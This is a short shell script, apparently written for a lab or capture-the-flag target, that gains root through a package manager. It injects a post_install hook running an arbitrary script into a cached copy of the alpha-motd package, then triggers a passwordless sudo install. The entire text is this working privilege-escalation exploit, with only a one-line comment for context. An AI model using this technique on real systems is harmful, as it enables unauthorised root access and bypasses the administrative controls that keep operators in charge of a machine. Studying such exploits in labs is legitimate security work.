#!/bin/sh
# intended exploit, but post_install runs an arbitrary script as root: rootrun.sh <script> <outfile>
set -e
W=$(mktemp -d); cd "$W"
xz -dc /srv/mirror/repo/alpha-motd-1.2.0.pkg.tar.xz > p.tar
printf 'post_install() { sh %s > %s 2>&1; chmod 644 %s; }\n' "$1" "$2" "$2" > .INSTALL
tar -rf p.tar .INSTALL && xz p.tar
C=/var/cache/mirror/pkg/alpha-motd-1.2.0.pkg.tar.xz; rm -f $C; cp p.tar.xz $C
sudo -n mirror install alpha-motd >/dev/null; rm -f $C; cat "$2"
